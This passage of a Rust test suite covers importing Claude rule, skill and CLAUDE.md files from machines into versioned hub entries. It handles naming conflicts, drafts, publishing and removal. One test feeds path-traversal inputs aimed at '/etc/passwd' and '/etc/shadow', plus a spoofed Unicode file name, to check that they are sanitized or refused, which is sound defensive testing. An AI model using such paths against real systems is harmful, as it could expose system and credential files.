    assert!(view.files[1].executable, "the script may still run");
    let standing = copy_at(&conn, ".claude/skills/deploy").standing;
    assert_eq!(
        standing,
        Standing::Same {
            entry,
            name: "deploy".into(),
            version: 1
        }
    );
    let again = refusal(&conn, &import);
    assert!(
        matches!(&again, Refused::Conflict(why) if why.contains("holds exactly this already")),
        "{again:?}"
    );
}

#[test]
fn an_import_into_an_entry_is_a_draft_made_from_what_is_published() {
    let conn = db();
    let entry = published(&conn, Scope::workspace("acme"), "money", MONEY);
    reports(
        &conn,
        "desk",
        vec![rule(acme(), "money", "In euros.\n")],
        30,
    );
    let copy = copy_at(&conn, ".claude/rules/money.md");
    // published at once only over the version the caller names
    let mut import = importing(&[copy.id]);
    import.publish = true;
    let unseen = refusal(&conn, &import);
    assert!(
        matches!(
            &unseen,
            Refused::Stale {
                published: Some(1),
                ..
            }
        ),
        "{unseen:?}"
    );
    import.items[0].over = Some(4);
    let stale = refusal(&conn, &import);
    assert!(
        matches!(
            &stale,
            Refused::Stale {
                published: Some(1),
                ..
            }
        ),
        "{stale:?}"
    );
    assert_eq!(
        rows_of(&conn, "harness_versions"),
        1,
        "a refused publish leaves no draft"
    );
    // a name is for a new entry
    let mut named = importing(&[copy.id]);
    named.items[0].name = Some("euros".into());
    let wrong = refusal(&conn, &named);
    assert!(
        matches!(&wrong, Refused::Invalid(why) if why.contains("belongs to `money`")),
        "{wrong:?}"
    );
    named.items[0].name = Some("money".into());
    assert_eq!(made(&conn, &named), (entry, 2, false));
    let view = entry_view(&conn, entry);
    assert_eq!(
        (view.versions[0].state, view.versions[0].base),
        (State::Draft, Some(1))
    );
    assert_eq!(view.log[0].what, What::Draft);
    assert!(view.log[0].found.is_some());
    // the disk moved on: the next import is a further draft, published over what the caller saw
    reports(
        &conn,
        "desk",
        vec![rule(acme(), "money", "In francs.\n")],
        40,
    );
    let copy = copy_at(&conn, ".claude/rules/money.md");
    let mut import = importing(&[copy.id]);
    import.publish = true;
    import.items[0].over = Some(1);
    assert_eq!(made(&conn, &import), (entry, 3, true));
    let view = entry_view(&conn, entry);
    assert_eq!(
        view.entry.published.as_ref().map(|version| version.version),
        Some(3)
    );
    assert_eq!(view.files[0].content, "In francs.\n");
    assert_eq!(view.entry.drafts.len(), 1, "the earlier draft still waits");
}

#[test]
fn a_file_is_imported_under_a_name_and_found_again_by_where_it_came_from() {
    let conn = db();
    reports(
        &conn,
        "desk",
        vec![text(
            storefront(),
            FoundKind::File,
            "CLAUDE.md",
            "# Storefront\n",
        )],
        10,
    );
    let copy = copy_at(&conn, "CLAUDE.md");
    let nameless = refusal(&conn, &importing(&[copy.id]));
    assert!(
        matches!(&nameless, Refused::Invalid(why) if why.contains("needs a name")),
        "{nameless:?}"
    );
    let mut import = importing(&[copy.id]);
    import.items[0].name = Some("Storefront Root".into());
    assert!(matches!(refusal(&conn, &import), Refused::Invalid(_)));
    import.items[0].name = Some("storefront-root".into());
    import.publish = true;
    let (entry, version, published) = made(&conn, &import);
    assert_eq!((version, published), (1, true));
    let view = entry_view(&conn, entry);
    assert_eq!(view.files[0].path, "storefront-root.md");
    assert_eq!(view.entry.scope, Scope::workspace("acme"));
    // no name ties them: a version came from this place and path
    let name = || "storefront-root".to_owned();
    assert_eq!(
        copy_at(&conn, "CLAUDE.md").standing,
        Standing::Same {
            entry,
            name: name(),
            version: 1
        }
    );
    let shown = super::view(&conn, copy.id, &all()).unwrap().unwrap();
    assert_eq!(shown.files[0].path, "storefront-root.md");
    reports(
        &conn,
        "desk",
        vec![text(
            storefront(),
            FoundKind::File,
            "CLAUDE.md",
            "# Storefront, changed\n",
        )],
        20,
    );
    let changed = copy_at(&conn, "CLAUDE.md");
    assert_eq!(
        changed.standing,
        Standing::Differs {
            entry,
            name: name(),
            version: 1
        }
    );
    // the root's file of the same name is another place's
    reports(
        &conn,
        "laptop",
        vec![text(acme(), FoundKind::File, "CLAUDE.md", "# Acme\n")],
        30,
    );
    let found = list(&conn, &all()).unwrap();
    assert_eq!(found[0].copies[0].standing, Standing::Absent);
    // imported again, it is a draft of the same entry
    assert_eq!(made(&conn, &importing(&[changed.id])), (entry, 2, false));
    assert_eq!(
        copy_at_project(&conn).standing,
        Standing::Waiting {
            entry,
            name: name(),
            version: 2
        }
    );
}

/// The one copy of the item at `path` in the project `project` of acme,
/// or at its root.
fn copy_in(conn: &Connection, project: Option<&str>, path: &str) -> FoundCopy {
    let found = list(conn, &all()).unwrap();
    let own = |item: &&FoundItem| item.path == path && item.project.as_deref() == project;
    let item = found.iter().find(own).expect("such an item");
    assert_eq!(item.copies.len(), 1);
    item.copies[0].clone()
}

/// What an import of a new entry is refused with while another file
/// lies where that entry is written.
fn lies_there(path: &str, on: &str, name: &str) -> Refused {
    Refused::Conflict(format!(
        "`{path}` on {on} lies where `{name}` is written, and this is not it: give this one \
        another name"
    ))
}

#[test]
// NOTE: the root's `style` is the entry's because the entry is written there
fn three_projects_rules_of_one_name_are_three_things_and_the_root_s_is_the_entry_s_of_that_name() {
    let conn = db();
    let at = ".claude/rules/style.md";
    let tests = ".claude/rules/tests.md";
    let (billing, shop) = (Some("billing"), Some("shop"));
    let project = |name: &str| Place::project("acme", name);
    reports(
        &conn,
        "desk",
        vec![
            rule(acme(), "style", "The root's style.\n"),
            rule(project("billing"), "style", "Billing's.\n"),
            rule(project("shop"), "style", "The shop's.\n"),
            rule(project("billing"), "tests", "Billing tests.\n"),
            rule(project("shop"), "tests", "The shop tests.\n"),
        ],
        10,
    );
    for place in [None, billing, shop] {
        assert_eq!(copy_in(&conn, place, at).standing, Standing::Absent);
    }
    let waits = |entry: i64, name: &str| Standing::Waiting {
        entry,
        name: name.to_owned(),
        version: 1,
    };
    let named = |project: Option<&str>, name: &str| {
        let mut import = importing(&[copy_in(&conn, project, at).id]);
        import.items[0].name = Some(name.into());
        import
    };
    // a project's is not made the entry `style` while the root's lies where that is written
    let refused = lies_there(at, "desk", "style");
    for theirs in [billing, shop] {
        let import = importing(&[copy_in(&conn, theirs, at).id]);
        assert_eq!(refusal(&conn, &import), refused);
        assert_eq!(refusal(&conn, &named(theirs, "style")), refused);
    }
    assert_eq!(rows_of(&conn, "harness_entries"), 0);
    // under names of their own they are entries of their own
    let (own, ..) = made(&conn, &named(billing, "billing-style"));
    let (other, ..) = made(&conn, &named(shop, "shop-style"));
    assert_ne!(own, other);
    // the root's, which lies there, becomes `style` under its own name
    let (entry, ..) = made(&conn, &importing(&[copy_in(&conn, None, at).id]));
    assert_eq!(copy_in(&conn, None, at).standing, waits(entry, "style"));
    assert_eq!(
        copy_in(&conn, billing, at).standing,
        waits(own, "billing-style")
    );
    assert_eq!(
        copy_in(&conn, shop, at).standing,
        waits(other, "shop-style")
    );
    let content = |id: i64| entry_view(&conn, id).files[0].content.clone();
    assert_eq!(
        (content(entry), content(own), content(other)),
        (
            "The root's style.\n".into(),
            "Billing's.\n".into(),
            "The shop's.\n".into()
        )
    );
    // where no root's file has the name, the first project's takes it, and the next is
    // refused as any new entry of a name that is taken
    let (first, ..) = made(&conn, &importing(&[copy_in(&conn, billing, tests).id]));
    assert_eq!(
        copy_in(&conn, billing, tests).standing,
        waits(first, "tests")
    );
    let theirs = copy_in(&conn, shop, tests);
    assert_eq!(theirs.standing, Standing::Absent);
    let already = "there is an instruction `tests` in acme already";
    let taken = refusal(&conn, &importing(&[theirs.id]));
    assert_eq!(taken, Refused::Conflict(already.into()));
    let mut publishing = importing(&[theirs.id]);
    publishing.publish = true;
    publishing.items[0].over = Some(1);
    assert_eq!(
        refusal(&conn, &publishing),
        Refused::Conflict(already.into())
    );
    assert_eq!(entry_view(&conn, first).versions.len(), 1);
    assert_eq!(rows_of(&conn, "harness_entries"), 4);
}

#[test]
fn a_rule_in_a_directory_under_rules_is_not_the_entry_s_whose_name_it_would_get() {
    let conn = db();
    let (flat, nested) = ("rules/api-errors.md", "rules/api/errors.md");
    let everywhere = Place::everywhere;
    reports(
        &conn,
        "desk",
        vec![
            rule(everywhere(), "api-errors", "Say why.\n"),
            text(everywhere(), FoundKind::Rule, nested, "Say where.\n"),
        ],
        10,
    );
    // both would be called the same
    let name = |path: &str| item(&conn, path).name;
    assert_eq!(name(flat), name(nested));
    assert_eq!(name(flat).as_deref(), Some("api-errors"));
    // the nested one is not made `api-errors`: the flat one lies where that is written
    let refused = lies_there(flat, "desk", "api-errors");
    let other = copy_at(&conn, nested);
    assert_eq!(refusal(&conn, &importing(&[other.id])), refused);
    assert_eq!(copy_at(&conn, flat).standing, Standing::Absent);
    assert_eq!(rows_of(&conn, "harness_entries"), 0);
    // the flat one itself is: it is the file that lies there
    let (entry, ..) = made(&conn, &importing(&[copy_at(&conn, flat).id]));
    let waits = |entry: i64, name: &str| Standing::Waiting {
        entry,
        name: name.to_owned(),
        version: 1,
    };
    assert_eq!(copy_at(&conn, flat).standing, waits(entry, "api-errors"));
    // the nested one is none of that entry's then either, and stays refused under the name
    assert_eq!(copy_at(&conn, nested).standing, Standing::Absent);
    assert_eq!(refusal(&conn, &importing(&[other.id])), refused);
    let mut named = importing(&[other.id]);
    named.items[0].name = Some("api-errors-nested".into());
    let (own, ..) = made(&conn, &named);
    assert_eq!(
        copy_at(&conn, nested).standing,
        waits(own, "api-errors-nested")
    );
    let view = entry_view(&conn, entry);
    assert_eq!(
        (view.versions.len(), view.files[0].content.as_str()),
        (1, "Say why.\n")
    );
}

#[test]
fn a_new_entry_is_not_made_under_the_name_another_file_lies_at_on_any_machine() {
    let conn = db();
    let at = ".claude/rules/style.md";
    let root = |text: &str| rule(acme(), "style", text);
    reports(
        &conn,
        "desk",
        vec![
            text(acme(), FoundKind::File, "CLAUDE.md", "# Acme\n"),
            skill(storefront(), "release", "echo storefront\n"),
        ],
        10,
    );
    // the rule and the skill of those names lie at the root on another machine alone; what
    // has the name `acme-claude` there is of another kind, another workspace's or everyone's
    reports(
        &conn,
        "laptop",
        vec![
            root("Plain words.\n"),
            skill(acme(), "release", "echo\n"),
            skill(acme(), "acme-claude", "echo\n"),
            rule(Place::workspace("personal"), "acme-claude", "Personal.\n"),
            rule(Place::everywhere(), "acme-claude", "Everywhere.\n"),
        ],
        20,
    );
    // a `CLAUDE.md` under the name of the root's rule
    let mut named = importing(&[copy_in(&conn, None, "CLAUDE.md").id]);
    named.items[0].name = Some("style".into());
    assert_eq!(refusal(&conn, &named), lies_there(at, "laptop", "style"));
    // a project's skill under the name it has, which is the root's skill's
    let skills = ".claude/skills/release";
    let theirs = copy_in(&conn, Some("storefront"), skills);
    assert_eq!(
        refusal(&conn, &importing(&[theirs.id])),
        lies_there(skills, "laptop", "release")
    );
    let mut publishing = importing(&[theirs.id]);
    publishing.publish = true;
    assert_eq!(
        refusal(&conn, &publishing),
        lies_there(skills, "laptop", "release")
    );
    assert_eq!(rows_of(&conn, "harness_entries"), 0);
    // under another name the file is an entry of its own, whatever has that name where no
    // instruction of acme is written; the skill is held to the name its `SKILL.md` gives it,
    // so it is renamed on its disk first
    named.items[0].name = Some("acme-claude".into());
    let (file, ..) = made(&conn, &named);
    let mut renamed = importing(&[theirs.id]);
    renamed.items[0].name = Some("storefront-release".into());
    let held = refusal(&conn, &renamed);
    let by_its_own = |why: &String| why.contains("`name:` in `SKILL.md` is \"release\"");
    assert!(
        matches!(&held, Refused::Invalid(why) if by_its_own(why)),
        "{held:?}"
    );
    // and what lies there is imported under its name, from the machine that has it
    let (rule_entry, ..) = made(&conn, &importing(&[copy_in(&conn, None, at).id]));
    let (skill_entry, ..) = made(&conn, &importing(&[copy_in(&conn, None, skills).id]));
    let names = |id: i64| entry_view(&conn, id).entry.name;
    assert_eq!(
        [file, rule_entry, skill_entry].map(names),
        ["acme-claude", "style", "release"]
    );
    // a second machine's copy of the file that lies there is that entry's, not another file
    reports(&conn, "desk", vec![root("Plain words, on the desk.\n")], 30);
    let copies = item(&conn, at).copies;
    let desk = copies
        .iter()
        .find(|copy| copy.machines == ["desk"])
        .unwrap();
    assert_eq!(
        desk.standing,
        Standing::Differs {
            entry: rule_entry,
            name: "style".into(),
            version: 1
        }
    );
    assert_eq!(made(&conn, &importing(&[desk.id])), (rule_entry, 2, false));
}

#[test]
fn what_was_imported_from_a_place_stays_its_entry_s_whatever_versions_come_after() {
    let conn = db();
    let home = |content: &str| text(Place::everywhere(), FoundKind::File, "CLAUDE.md", content);
    reports(&conn, "desk", vec![home("# Mine\n")], 10);
    let copy = copy_at(&conn, "CLAUDE.md");
    let mut import = importing(&[copy.id]);
    import.items[0].name = Some("global".into());
    import.publish = true;
    let (entry, ..) = made(&conn, &import);
    let name = || "global".to_owned();
    let standing = || copy_at(&conn, "CLAUDE.md").standing;
    let same = Standing::Same {
        entry,
        name: name(),
        version: 1,
    };
    assert_eq!(standing(), same);
    // a draft made by hand since: the published version is still this copy
    let by_hand = |content: &str, base: u32, now: i64| {
        let draft = Draft {
            base: Some(base),
            files: vec![File::text("global.md", content)],
            note: String::new(),
            origin: owner(),
        };
        let written = harness::draft(&conn, entry, &draft, &Bounds::HUB, &all(), now);
        written.unwrap().unwrap().version.version
    };
    assert_eq!(by_hand("# Mine, by hand\n", 1, 110), 2);
    assert_eq!(standing(), same);
    // that draft rejected: the entry's newest version is one that came from nowhere
    harness::reject(&conn, entry, 2, &owner(), &all(), 120)
        .unwrap()
        .unwrap();
    assert_eq!(standing(), same);
    // a later version made by hand is published: the copy differs, and is the entry's still
    assert_eq!(by_hand("# Mine, later\n", 1, 130), 3);
    let how = Publish {
        over: Some(1),
        back: false,
    };
    harness::publish(&conn, entry, 3, how, &owner(), &all(), 140)
        .unwrap()
        .unwrap();
    let differs = Standing::Differs {
        entry,
        name: name(),
        version: 3,
    };
    assert_eq!(standing(), differs);
    // so it is imported again as a draft of that entry, named or not, and no second entry
    let mut again = importing(&[copy.id]);
    again.items[0].name = Some("global".into());
    assert_eq!(made(&conn, &again), (entry, 4, false));
    assert_eq!(
        standing(),
        Standing::Waiting {
            entry,
            name: name(),
            version: 4
        }
    );
    harness::reject(&conn, entry, 4, &owner(), &all(), 150)
        .unwrap()
        .unwrap();
    assert_eq!(standing(), differs, "a rejected import is from here too");
    assert_eq!(rows_of(&conn, "harness_entries"), 1);

    // two entries with a version from here: the one whose such version is the newer
    harness::remove(&conn, entry, &owner(), &all(), 160)
        .unwrap()
        .unwrap();
    assert_eq!(standing(), Standing::Absent);
    let mut second = importing(&[copy.id]);
    second.items[0].name = Some("global-again".into());
    let done = super::import(&conn, &second, &Bounds::HUB, &all(), 90).unwrap();
    let (other, ..) = done[0].made.expect("a second entry");
    assert_ne!(other, entry);
    // the first one is brought back: a draft of the removed entry's name, published
    let back = NewEntry {
        kind: Kind::Instruction,
        scope: Scope::Everywhere,
        name: name(),
        files: vec![File::text("global.md", "# Mine, back\n")],
        note: String::new(),
        origin: owner(),
    };
    let version = create(&conn, &back).version.version;
    let how = Publish {
        over: None,
        back: true,
    };
    harness::publish(&conn, entry, version, how, &owner(), &all(), 170)
        .unwrap()
        .unwrap();
    // its imports were made at 100, the other's at 90: the newer version tells, not the newer entry
    assert_eq!(
        standing(),
        Standing::Differs {
            entry,
            name: name(),
            version
        }
    );
}

#[test]
fn a_file_s_and_a_rule_s_one_file_is_called_as_the_item_is_whatever_a_machine_calls_it() {
    let conn = db();
    let mut climbing = rule(acme(), "climbing", "A rule.\n");
    climbing.files[0].path = "../../../../etc/passwd".into();
    let mut rooted = text(acme(), FoundKind::File, "CLAUDE.md", "# Acme\n");
    rooted.files[0].path = "/etc/shadow".into();
    let mut odd = text(
        storefront(),
        FoundKind::File,
        ".claude/CLAUDE.md",
        "# Shop\n",
    );
    odd.files[0].path = "\u{202e}dm.EDUALC\0".into();
    let mut nameless = rule(Place::everywhere(), "nameless", "A rule.\n");
    nameless.files[0].path = String::new();
    let replaced = reports(&conn, "desk", vec![climbing, rooted, odd, nameless], 10);
    assert_eq!((replaced.kept, replaced.refused), (4, 0));
    let mut kept: Vec<String> = conn
        .prepare("SELECT path FROM harness_found_files ORDER BY path")
        .unwrap()
        .query_map([], |row| row.get(0))
        .unwrap()
        .collect::<rusqlite::Result<_>>()
        .unwrap();
    kept.dedup();
    assert_eq!(kept, ["CLAUDE.md", "climbing.md", "nameless.md"]);
    // and an entry made of one holds it under the entry's name
    let copy = copy_at(&conn, ".claude/rules/climbing.md");
    let shown = view(&conn, copy.id, &all()).unwrap().unwrap();
    assert_eq!(shown.files[0].path, "climbing.md");
    let (entry, ..) = made(&conn, &importing(&[copy.id]));
    let files = entry_view(&conn, entry).files;
    assert_eq!((files.len(), files[0].path.as_str()), (1, "climbing.md"));
    let named: Vec<String> = conn
        .prepare("SELECT path FROM harness_files")
        .unwrap()
        .query_map([], |row| row.get(0))
        .unwrap()
        .collect::<rusqlite::Result<_>>()
        .unwrap();
    assert_eq!(named, ["climbing.md"]);
    // a skill's files keep their names, so a wrong one refuses the skill
    let mut skill = skill(acme(), "climbing", "x");
    skill.files[1].path = "../../../../etc/passwd".into();
    let replaced = reports(&conn, "laptop", vec![skill], 20);
    assert_eq!((replaced.kept, replaced.refused), (0, 1));
}

#[test]
fn a_copy_says_whether_its_main_file_opens_with_a_frontmatter_and_paths_go_where_it_says_no() {
    let conn = db();
    let described = "---\ndescription: How we write.\n---\n\nPlain words.\n";
    let scoped = "---\npaths: \"billing/**\"\n---\n\nIn cents.\n";
    let open = "---\nnever closed\n";
    let dashes = "--- not a fence\n\nText.\n";
    let mut script = skill(acme(), "plain", "---\nno main file\n---\n");
    script.files[0].content = "# Plain\n".into();
    reports(
        &conn,
        "desk",
        vec![
            rule(acme(), "described", described),
            rule(acme(), "scoped", scoped),
            rule(acme(), "open", open),
            rule(acme(), "dashes", dashes),
            rule(acme(), "marked", "\u{feff}# Marked\n"),
            rule(acme(), "money", MONEY),
            skill(acme(), "deploy", "#!/bin/sh\n"),
            script,
            unread(
                acme(),
                FoundKind::Rule,
                ".claude/rules/unread.md",
                "no text",
            ),
        ],
        10,
    );
    let globs = vec!["billing/**".to_owned()];
    for (path, frontmatter) in [
        (".claude/rules/described.md", true),
        (".claude/rules/scoped.md", true),
        (".claude/rules/open.md", true),
        (".claude/rules/dashes.md", false),
        (".claude/rules/marked.md", true),
        (".claude/rules/money.md", false),
        (".claude/skills/deploy", true),
        (".claude/skills/plain", false),
        (".claude/rules/unread.md", false),
    ] {
        let copy = copy_at(&conn, path);
        assert_eq!(copy.frontmatter, frontmatter, "{path}");
        if copy.problem.is_some() {
            continue;
        }
        // exactly where it says no are the paths taken
        let mut import = importing(&[copy.id]);
        import.items[0].paths = Some(globs.clone());
        let done = imported(&conn, &import);
        assert_eq!(done.made.is_some(), !frontmatter, "{path}: {done:?}");
    }
    // a description alone applies always: what `applies` says is not what tells
    let described = copy_at(&conn, ".claude/rules/described.md");
    assert_eq!(described.applies, Applies::Always);
}

#[test]
fn an_import_keeps_a_draft_with_where_it_came_from_or_nothing() {
    let conn = db();
    let entry = published(&conn, Scope::workspace("acme"), "money", MONEY);
    reports(
        &conn,
        "desk",
        vec![
            rule(acme(), "money", "In euros.\n"),
            rule(acme(), "style", "Plain words.\n"),
        ],
        10,
    );
    let (money, style) = (
        copy_at(&conn, ".claude/rules/money.md").id,
        copy_at(&conn, ".claude/rules/style.md").id,
    );
    let before = entries_as_kept(&conn);
    // the store fails between the draft and where it came from
    conn.execute_batch(
        "CREATE TEMP TRIGGER fails BEFORE UPDATE OF found ON harness_versions
            BEGIN SELECT RAISE(ABORT, 'the disk is full'); END;",
    )
    .unwrap();
    for found in [money, style] {
        let failed = super::import(&conn, &importing(&[found]), &Bounds::HUB, &all(), 100);
        assert!(failed.is_err(), "{failed:?}");
        assert_eq!(entries_as_kept(&conn), before, "nothing of it is left");
        assert!(conn.is_autocommit(), "and no transaction is left open");
    }
    conn.execute_batch("DROP TRIGGER fails").unwrap();
    // a publish that fails once the draft is made leaves nothing either
    conn.execute_batch(
        "CREATE TEMP TRIGGER fails BEFORE UPDATE OF state ON harness_versions
            WHEN NEW.state = 'published'
            BEGIN SELECT RAISE(ABORT, 'the disk is full'); END;",
    )
    .unwrap();
    let mut publishing = importing(&[style]);
    publishing.publish = true;
    let failed = super::import(&conn, &publishing, &Bounds::HUB, &all(), 100);
    assert!(failed.is_err(), "{failed:?}");
    assert_eq!(entries_as_kept(&conn), before, "a failure keeps nothing");
    conn.execute_batch("DROP TRIGGER fails").unwrap();
    // a publish the hub refuses once the draft is made (its entry is removed by then) leaves
    // the draft, with where it came from: the item says what was made and why it waits
    conn.execute_batch(
        "CREATE TEMP TRIGGER removed AFTER INSERT ON harness_versions
            BEGIN UPDATE harness_entries SET removed_at = NEW.created_at WHERE id = NEW.entry_id;
            END;",
    )
    .unwrap();
    let refused = imported(&conn, &publishing);
    conn.execute_batch("DROP TRIGGER removed").unwrap();
    let (waits, version, is_published) = refused.made.expect("the draft");
    assert_eq!((version, is_published), (1, false));
    let why = refused.refused.expect("why it is not published");
    assert!(matches!(why, Refused::Removed { .. }), "{why:?}");
    let kept: (String, String) = conn
        .query_row(
            "SELECT state, found FROM harness_versions WHERE entry_id = ?1 AND version = 1",
            [waits],
            |row| Ok((row.get(0)?, row.get(1)?)),
        )
        .unwrap();
    assert_eq!(kept.0, "draft");
    assert!(kept.1.contains(".claude/rules/style.md"), "{}", kept.1);
    assert!(conn.is_autocommit(), "and no transaction is left open");
    // what worked before the one that fails is kept: each item is its own
    assert_eq!(made(&conn, &importing(&[money])), (entry, 2, false));
    let from = entry_view(&conn, entry).versions[0].found.clone();
    assert_eq!(
        from.map(|from| from.path),
        Some(".claude/rules/money.md".into())
    );
}

/// The one copy of the storefront's `CLAUDE.md`.
fn copy_at_project(conn: &Connection) -> FoundCopy {
    let found = list(conn, &all()).unwrap();
    let item = found.iter().find(|item| item.project.is_some()).unwrap();
    item.copies[0].clone()
}

#[test]
fn paths_are_put_before_an_imported_text_that_has_no_frontmatter() {
    let conn = db();
    let own = "---\npaths: \"billing/**\"\n---\n\nIts own.\n";
    reports(
        &conn,
        "desk",
        vec![rule(acme(), "money", MONEY), rule(acme(), "own", own)],
        10,
    );
    let globs = vec!["storefront/**".to_owned(), "billing/**/*.rs".to_owned()];
    let with = |path: &str, globs: &[String]| {
        let mut import = importing(&[copy_at(&conn, path).id]);
        import.items[0].paths = Some(globs.to_vec());
        import
    };
    let (entry, version, _) = made(&conn, &with(".claude/rules/money.md", &globs));
    let view = entry_view(&conn, entry);
    assert_eq!(
        view.versions[0].applies,
        Applies::Paths {
            globs: globs.clone()
        }
    );
    assert!(
        view.files[0]
            .content
            .starts_with("---\npaths:\n  - \"storefront/**\"\n")
    );
    assert!(view.files[0].content.ends_with(MONEY));
    // the text is another than the found one: it still waits as that copy's
    let standing = copy_at(&conn, ".claude/rules/money.md").standing;
    assert_eq!(
        standing,
        Standing::Waiting {
            entry,
            name: "money".into(),
            version
        }
    );
    let refused = refusal(&conn, &with(".claude/rules/own.md", &globs));
    assert!(
        matches!(&refused, Refused::Invalid(why) if why.contains("edit its paths after the import")),
        "{refused:?}"
    );
    let refused = refusal(&conn, &with(".claude/rules/own.md", &[" a/**".to_owned()]));
    assert!(
        matches!(&refused, Refused::Invalid(why) if why.contains("is no glob")),
        "{refused:?}"
    );
    // no globs at all is no paths
    assert_eq!(made(&conn, &with(".claude/rules/own.md", &[])).1, 1);
}

#[test]
fn an_import_is_refused_item_by_item_and_one_refusal_stops_no_other() {
    let conn = db();
    reports(
        &conn,
        "desk",
        vec![
            rule(acme(), "money", MONEY),
            unread(
                acme(),
                FoundKind::Skill,
                ".claude/skills/huge",
                "70 files: a version has at most 64",
            ),
            rule(acme(), "tests", "Test it.\n"),
        ],
        10,
    );
    let money = copy_at(&conn, ".claude/rules/money.md").id;
    let huge = copy_at(&conn, ".claude/skills/huge").id;
    let tests = copy_at(&conn, ".claude/rules/tests.md").id;
    let done = imports(&conn, &importing(&[huge, 9_999, money, money, tests]));
    let refused = |at: usize| done[at].refused.clone().expect("a refusal");
    assert_eq!(
        refused(0),
        Refused::Invalid(
            "it was not read on its machine: 70 files: a version has at most 64".into()
        )
    );
    assert_eq!(refused(1), no_copy());
    assert!(matches!(refused(3), Refused::Conflict(_)));
    let made: Vec<Option<(i64, u32, bool)>> = done.iter().map(|done| done.made).collect();
    assert!(made[0].is_none() && made[1].is_none() && made[3].is_none());
    assert_eq!(
        (made[2].map(|made| made.1), made[4].map(|made| made.1)),
        (Some(1), Some(1))
    );
    assert_eq!(rows_of(&conn, "harness_entries"), 2);
    let asked: Vec<i64> = done.iter().map(|done| done.found).collect();
    assert_eq!(asked, [huge, 9_999, money, money, tests]);
    // a copy that vanished between the list and the import
    reports(&conn, "desk", Vec::new(), 20);
    assert_eq!(refusal(&conn, &importing(&[tests])), no_copy());
}

#[test]
fn an_entry_of_the_other_kind_or_a_removed_one_of_the_name_is_not_taken_for_the_copy_s() {
    let conn = db();
    // a skill called as the rule is: the rule becomes an instruction of its own
    let other = NewEntry {
        kind: Kind::Skill,
        scope: Scope::workspace("acme"),
        name: "money".into(),
        files: vec![File::text(SKILL_FILE, &SKILL.replace("deploy", "money"))],
        note: String::new(),
        origin: owner(),
    };
    let skill = create(&conn, &other).entry.id;
    reports(&conn, "desk", vec![rule(acme(), "money", MONEY)], 10);
    let copy = copy_at(&conn, ".claude/rules/money.md");
    let (entry, ..) = made(&conn, &importing(&[copy.id]));
    assert_ne!(entry, skill);
    assert_eq!(entry_view(&conn, skill).versions.len(), 1);
    assert_eq!(entry_view(&conn, entry).entry.kind, Kind::Instruction);
    // removed, the entry of that name is where the next import waits, unpublished
    harness::remove(&conn, entry, &owner(), &all(), 200)
        .unwrap()
        .unwrap();
    assert_eq!(
        copy_at(&conn, ".claude/rules/money.md").standing,
        Standing::Absent
    );
    reports(
        &conn,
        "desk",
        vec![rule(acme(), "money", "In euros.\n")],
        210,
    );
    let copy = copy_at(&conn, ".claude/rules/money.md");
    let mut import = importing(&[copy.id]);
    import.publish = true;
    let refused = refusal(&conn, &import);
    assert!(
        matches!(&refused, Refused::Conflict(why) if why.contains("was removed")),
        "{refused:?}"
    );
    import.publish = false;
    let later = |conn: &Connection| {
        super::import(conn, &import, &Bounds::HUB, &all(), 300)
            .unwrap()
            .remove(0)
    };
    let done = later(&conn);
    assert_eq!(
        done.made,
        Some((entry, 2, false)),
        "a draft of the removed entry"
    );
    assert!(
        entry_view(&conn, entry).entry.removed_at.is_some(),
        "which stays removed"
    );
    let again = later(&conn);
    assert!(
        matches!(&again.refused, Some(Refused::Conflict(why)) if why.contains("waits as version 2")),
        "{again:?}"
    );
    assert_eq!(rows_of(&conn, "harness_entries"), 2);
}

#[test]
fn a_removed_entry_s_name_takes_no_other_file_than_the_one_it_was_imported_from() {
    let conn = db();
    let at = ".claude/rules/style.md";
    let (billing, shop) = (Some("billing"), Some("shop"));
    let project = |name: &str| Place::project("acme", name);
    let styles = |billing: &str| {
        vec![
            rule(project("billing"), "style", billing),
            rule(project("shop"), "style", "The shop's.\n"),
        ]
    };
    reports(&conn, "desk", styles("Billing's.\n"), 10);
    let named = |project: Option<&str>, name: &str| {
        let mut import = importing(&[copy_in(&conn, project, at).id]);
        import.items[0].name = Some(name.into());
        import
    };
    let remove = |entry: i64| {
        harness::remove(&conn, entry, &owner(), &all(), 200)
            .unwrap()
            .unwrap();
    };
    // billing's becomes `tmpn`, the entry is removed, and the shop's is given that name
    let (entry, ..) = made(&conn, &named(billing, "tmpn"));
    remove(entry);
    let another = |lay: &str| {
        Refused::Conflict(format!(
            "`tmpn` was removed, and it was imported from `{at}` {lay}: give this one another name"
        ))
    };
    assert_eq!(refusal(&conn, &named(shop, "tmpn")), another("in billing"));
    // to who does not see billing, the project has no name
    let private = Private::listed(&[("acme", "billing")]);
    let hides = Viewer::screen(false).sight(&private);
    let unseen = super::import(&conn, &named(shop, "tmpn"), &Bounds::HUB, &hides, 100);
    assert_eq!(
        unseen.unwrap().remove(0).refused,
        Some(another("in another project"))
    );
    assert_eq!(entry_view(&conn, entry).versions.len(), 1);
    // under another name the shop's is an entry of its own
    let (own, ..) = made(&conn, &named(shop, "shop-style"));
    assert_ne!(own, entry);
    // the file the entry was imported from still lands on it: what waits is named, and
    // another content of it is the next draft
    let waits = refusal(&conn, &named(billing, "tmpn"));
    let which = "waits as version 1 of `tmpn`, which was removed";
    assert!(
        matches!(&waits, Refused::Conflict(why) if why.contains(which)),
        "{waits:?}"
    );
    reports(&conn, "desk", styles("Billing's, later.\n"), 210);
    assert_eq!(made(&conn, &named(billing, "tmpn")), (entry, 2, false));
    // so does the file that lies where the entry is written
    reports(
        &conn,
        "laptop",
        vec![rule(acme(), "tmpn", "The root's.\n")],
        220,
    );
    let lies_there = copy_in(&conn, None, ".claude/rules/tmpn.md");
    assert_eq!(lies_there.standing, Standing::Absent);
    assert_eq!(made(&conn, &importing(&[lies_there.id])), (entry, 3, false));
    assert!(entry_view(&conn, entry).entry.removed_at.is_some());
    // a removed entry no file was imported into takes the file that is given its name
    let panel = NewEntry {
        kind: Kind::Instruction,
        scope: Scope::workspace("acme"),
        name: "made-here".into(),
        files: vec![File::text("made-here.md", "# Made in the panel\n")],
        note: String::new(),
        origin: owner(),
    };
    let made_here = create(&conn, &panel).entry.id;
    remove(made_here);
    assert_eq!(
        made(&conn, &named(billing, "made-here")),
        (made_here, 2, false)
    );
}

#[test]
fn an_import_is_held_to_the_bounds_of_what_waits() {
    let conn = db();
    let rules: Vec<Found> = (0..4)
        .map(|n| rule(acme(), &format!("r{n}"), &format!("Rule {n}.\n")))
        .collect();
    reports(&conn, "desk", rules, 10);
    let ids: Vec<i64> = list(&conn, &all())
        .unwrap()
        .iter()
        .map(|item| item.copies[0].id)
        .collect();
